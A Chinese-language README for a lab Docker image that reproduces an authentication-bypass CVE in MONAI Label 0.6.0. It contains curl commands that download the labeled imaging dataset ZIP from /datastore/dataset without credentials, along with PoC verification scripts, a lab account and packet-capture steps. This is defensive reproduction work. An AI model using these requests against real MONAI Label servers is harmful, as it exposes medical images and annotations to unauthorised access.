# MONAI Label 0.6.0 漏洞复现镜像（CVE-2026-163532）

最小复现环境：MONAI Label **0.6.0**（PyPI 官方 wheel `monailabel==0.6.0`，未改一行源码）+ 最小
`MONAILabelApp` + 一个已标注的占位 NIfTI 研究文件（`studies/study001.nii.gz` 与
`studies/labels/final/study001.nii.gz`），并**开启认证**运行
（`MONAI_LABEL_AUTH_ENABLE=true` + 镜像内置的一次性实验 `users.json`）。

种子漏洞 **CVE-2026-163532**（CWE-306，CVSS 7.5，受影响范围 `0.5.2 ≤ v < 0.7.0`）：
`monailabel/endpoints/datastore.py` 的 `api_download_dataset()`（路由 `GET /datastore/dataset`）
没有任何 FastAPI 鉴权依赖 —— 同文件其它路由都声明了 `Depends(get_basic_user / get_annotator_user /
get_admin_user)`，唯独它没有。因此即使服务开启了认证，**不带任何凭据**请求
`GET /datastore/dataset` 也会返回 200 和 ZIP 包，内含数据集影像、标注与 `metadata.json`。
详见 `REPORT-CVE-2026-163532.md`。

## 版本与范围（为什么是 0.6.0 而不是 0.7.0 / 0.8.8）

- 用 PyPI 官方 wheel 对比 `monailabel/endpoints/datastore.py`：
  - **0.6.0**：`async def api_download_dataset(limit_cases: Optional[int] = None)` —— **无鉴权依赖**；
  - **0.7.0**：`user: User = Depends(RBAC(settings.MONAI_LABEL_AUTH_ROLE_ANNOTATOR))` —— **已修复**；
  - **0.8.8**：同样带 `Depends(RBAC(...))`，**不在受影响范围**（本轮另一个 canonical 项目
    `monailabel_0.8.8` 未被触碰）。
- 修复随 **0.7.0** 发布（上游 commit `01d6555e620b08ca6663993f508ce72b128c77c0`），
  受影响范围 `< 0.7.0`，选区间内最新的受影响版本 **0.6.0** 建 canonical 目录。

## 交付物与导入

- 镜像 tar 在**交付目录之外**的外部 tar 目录（本次交付位于 base 目录下的 `docker_tar/`）；
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes` 为准；交付目录内不含任何 `*.tar`。
- 导入与自发现镜像名：

```bash
docker load -i monailabel_0.6.0.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':0\.6\.0$' | head -1)
docker image inspect "$IMG" --format '{{.Id}}'   # 应为 MANIFEST.json 的 image.digest
```

- 镜像 digest：`sha256:989959842d085eda4203be183469169ece8f67e94bfa77b315cb21c37d0c539a`
  （tag `monailabel:0.6.0`）。
- 外部 tar：`docker_tar/monailabel_0.6.0.tar`，2,671,086,592 字节，
  sha256 `2c886eb85ce46a0be8a14ae12125d85d0bb253d5c91bdc769fe19eb602584201`。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：profile `repro-rebuild`，
  before 3,596,226,447 字节 → after 2,651,572,313 字节；方法：`pip install --no-cache-dir`
  （不保留 pip 缓存层）、删除 `__pycache__`/`*.pyc`、删除随包附带的测试目录、同层清理临时 wheel 与缓存。
  before 镜像（`monailabel:0.6.0-before`，同 Dockerfile 但无同层清理）只在构建期存在，不随交付。
- 依赖说明与**与上游默认安装的差异**（均与漏洞路径无关，详见报告 §3）：
  - 基础镜像 `python:3.12-slim`；`monailabel==0.6.0` 以 `--no-deps` 安装，依赖子集按
    `monailabel.app` 实际导入链装（fastapi 0.78.0 / uvicorn 0.17.6 / pydantic 1.10.27 /
    python-jose[cryptography] 3.3.0 / passlib / bcrypt / dicomweb-client 0.56.2 / pydicom 2.3.0 /
    pydicom-seg 0.4.1 / girder-client 3.1.14 / SimpleITK 2.6.0 / itk 5.4.8 / nibabel / requests 等）。
  - `monai==1.1.0`（0.6.0 同期版本；更新 monai 移除了 0.6.0 导入的 `monai.data.write_nifti`）；
    CPU `torch==2.5.1` / `torchvision==0.20.1`（PyTorch CPU wheel 源），无 CUDA、无模型推理。
  - 0.6.0 的 `PyYAML==6.0` / `python-multipart==0.0.5` 在 Python 3.12 上装不上，改用
    `PyYAML==6.0.1` / `python-multipart==0.0.6`；`pydantic 1.10.27` 是 Python 3.12.4+ 可用的
    最新 1.10.x（FastAPI 0.78 要求 pydantic < 2）。
  - `sitecustomize.py`（镜像内 `/usr/local/lib/python3.12/site-packages/sitecustomize.py`）
    补回 Python 3.12 移除的 `FileFinder.find_module` / `Loader.load_module` 两个旧导入钩子，
    让 `monai 1.1.0` 的 `import monai` 能跑；**不修改 monai / monailabel 任何源码**。

## 启动

```bash
docker rm -f monai-w029-run 2>/dev/null
docker run -d --name monai-w029-run -p 127.0.0.1::8000 monailabel:0.6.0
docker port monai-w029-run 8000        # 查看宿主端口（每次重建都重新分配，必须现查）
```

- 容器内监听 `0.0.0.0:8000`（uvicorn 默认绑定，启动日志 `Uvicorn running on http://0.0.0.0:8000`）。
- 镜像默认 `ENV MONAI_LABEL_AUTH_ENABLE=true`、`MONAI_LABEL_AUTH_DB=/opt/auth/users.json`，
  启动日志会打印 `ENV SETTINGS:: MONAI_LABEL_AUTH_ENABLE = True`。
- 启动约 3–8 秒（导入 torch/monai）。就绪判断：

```bash
PORT=$(docker port monai-w029-run 8000 | awk -F: '{print $2}')
curl -sS --noproxy '*' -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$PORT/datastore/"   # 401 即就绪
```

## 默认凭据 / 认证

- 镜像**开启认证**：`/datastore/`、`/info/`、`/datastore/image`、`/datastore/label` 等端点
  无凭据一律 401 `{"detail":"Not authenticated"}`。
- 镜像内置一个**一次性实验账号**（仅用于对照组的 `POST /token`，不是真实凭据，也不属于目标系统）：
  `labuser` / `LabPass-2027-w029`（scopes `user` + `annotator`，bcrypt 哈希在
  `/opt/auth/users.json`）。示例：

```bash
TOKEN=$(curl -sS --noproxy '*' -X POST -d 'username=labuser&password=LabPass-2027-w029' \
  "http://127.0.0.1:$PORT/token" | python3 -c 'import json,sys;print(json.load(sys.stdin)["access_token"])')
curl -sS --noproxy '*' -H "Authorization: Bearer $TOKEN" "http://127.0.0.1:$PORT/datastore/"   # 200
```

- **漏洞触发不需要任何凭据**：

```bash
curl -sS --noproxy '*' -o /tmp/dataset.zip -w '%{http_code}\n' "http://127.0.0.1:$PORT/datastore/dataset"
# 200
unzip -l /tmp/dataset.zip     # image/study001.nii.gz  label/study001.nii.gz  metadata.json
```

## 一键验证

```bash
cat /home/wsl/chat/monailabel_0.6.0/evidence/SHA256SUMS   # pcap 校验和
cd /home/wsl/chat/monailabel_0.6.0
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-163532.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-163532 \
    --nonce RV-18d4ce5ad3c4636c93b822e6 \
    --project . --update-manifest
# 末行：REPRO_VERIFY: PASS
```

PoC 断言（`poc/cve-2026-163532.py`，全部在开启认证的实例上）：
无凭据 `GET /datastore/`、`/info/`、`/datastore/image`、`/datastore/label` → 401；
`POST /token`（实验账号）→ 200 JWT，携带 JWT 的同批请求 → 200 并列 `study001`、给出影像/标注字节；
**无凭据 `GET /datastore/dataset` → 200**，响应是 ZIP（854 字节），含
`image/study001.nii.gz` + `label/study001.nii.gz` + `metadata.json`，影像/标注与认证下载**逐字节一致**；
伪造 `Authorization: Bearer not.a.real.jwt` 仍 200（该路由不评估凭据）。

手工抓包复跑（WSL 上 `repro-verify --capture-port` 的自动抓包在 PoC 结束即刻 stop，实测会截断，
只录到前 5 个请求、丢 `GET /datastore/dataset`；因此用 playbook 的手工抓包 + `--nonce` 复跑）：

```bash
bash /home/wsl/yixuan_skills/vul/kit/scripts/capture-pcap.sh start w029-manual --port "$PORT" --iface any --max-secs 60
REPRO_NONCE=<STARTED 行里的 nonce> python3 poc/cve-2026-163532.py --target "http://127.0.0.1:$PORT"
sleep 2
bash /home/wsl/yixuan_skills/vul/kit/scripts/capture-pcap.sh stop w029-manual
bash /home/wsl/yixuan_skills/vul/kit/scripts/capture-pcap.sh archive w029-manual evidence/CVE-2026-163532.pcap --force
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-163532.py \
    --target "http://127.0.0.1:$PORT" --cve CVE-2026-163532 --nonce <同一 nonce> --project . --update-manifest
```

当前交付的 `evidence/CVE-2026-163532.pcap` 就是手工抓包的 128 帧结果
（sha256 `f267674919ebd40702093988a3682a47f3d7d4a06d6fa332a21e7704ffa964fa`，
nonce `RV-18d4ce5ad3c4636c93b822e6`，含两次 `GET /datastore/dataset`）。

## 扩展检索

见 `docs/CVE-2026-163532-nvd-candidates.md`：`nvd-search.sh` 以 CPE 关键词 `monai-label`
走 CVE.org 通道（NVD 网页通道未解析出结果）命中 4 条、选出 2 条
（CVE-2026-163527、CVE-2026-163531），但两者**都已在 `RUN_DIR/known_cves.txt`（历史 PASS）**，
按规则跳过未复现；另一条 CVE-2026-133968 为其它产品被跳过。本轮无新增扩展复现条目。
（`nvd-search.sh` 本轮不支持 `--exclude-ids-file`，排除列表为人工比对 known_cves.txt，已在候选文档记录。）

## 已知现象

- 首次请求前启动需 3–8 秒（导入 torch/monai）；`GET /datastore/` 返回 401 即就绪。
- `GET /datastore/dataset` 的响应 `content-type` 是 `application/octet-stream`（`FileResponse` 用
  临时文件路径猜 MIME，临时文件没有 `.zip` 后缀），但响应体就是标准 ZIP（magic `PK`）。
- `get_dataset_archive()` 只把**有 `final` 标签**的影像打进 ZIP；没有标签时该函数
  `assert len(dl) > 0` 会 500，所以镜像预置了 `study001` 及其 `final` 标签。
- `/datastore/<id>` 目录内 `study001` 的 `ts` 时间戳由启动时会写入 `datastore_v2.json`，属正常。
- 容器内无模型（`/info/` 的 `models: {}`），`/infer`、`/train` 等任务端点属预期不可用。

## 安全声明

- 该镜像默认**监听 0.0.0.0:8000** 且其 `GET /datastore/dataset` 端点在开启认证时仍可未认证访问，
  且内置了实验口令。**严禁把容器端口暴露到公网或任何不可信网络**；仅在本地回环 / 隔离实验室网络使用，
  用完 `docker rm -f monai-w029-run`。

## 这个环境不展示什么（边界）

- 不演示模型推理/训练（镜像无模型）；不演示真实多人/Keycloak 部署（0.6.0 用本地 `users.json`）。
- 不包含 0.7.0 修复版镜像；修复对比来自 PyPI 官方 wheel 0.6.0 与 0.7.0 的源码。
- 未逐个复现 0.5.2 等其它受影响版本；未测试远程 datastore 后端（DICOMweb/DSA/XNAT）。
- 容器只发布到宿主回环，未从第二台主机实测跨主机可达性（`0.0.0.0` 绑定由启动日志证实）。

## 目录结构与证据

- `MANIFEST.json` —— 交付契约（镜像 digest/tar/slimming、CVE 条目、nonce、pcap 校验和）
- `REPORT-CVE-2026-163532.md` —— 复现报告（结论、环境、步骤、PCAP 摘要、对照、边界）
- `poc/cve-2026-163532.py` —— 单文件 PoC（末行 `REPRO_VERDICT: PASS ...`）
- `evidence/CVE-2026-163532.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 真实抓包与索引
- `docs/CVE-2026-163532-nvd-candidates.md` —— 扩展候选检索文档（候选/跳过/降级说明）

## 漏洞状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-163532 | PASS | 128 | evidence/CVE-2026-163532.pcap | poc/cve-2026-163532.py | REPORT-CVE-2026-163532.md | MONAI Label 0.6.0 with MONAI_LABEL_AUTH_ENABLE=true: unauthenticated /datastore/, /info/, /datastore/image, /datastore/label -> 401 while lab-account JWT -> 200; unauthenticated GET /datastore/dataset -> 200 ZIP (854 bytes) with image/study001.nii.gz + label/study001.nii.gz + metadata.json byte-identical to authenticated downloads (image sha256=3a94b0f9b1e7b3df…, label sha256=85b7a68114bb0c3f…); bogus bearer token also 200 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
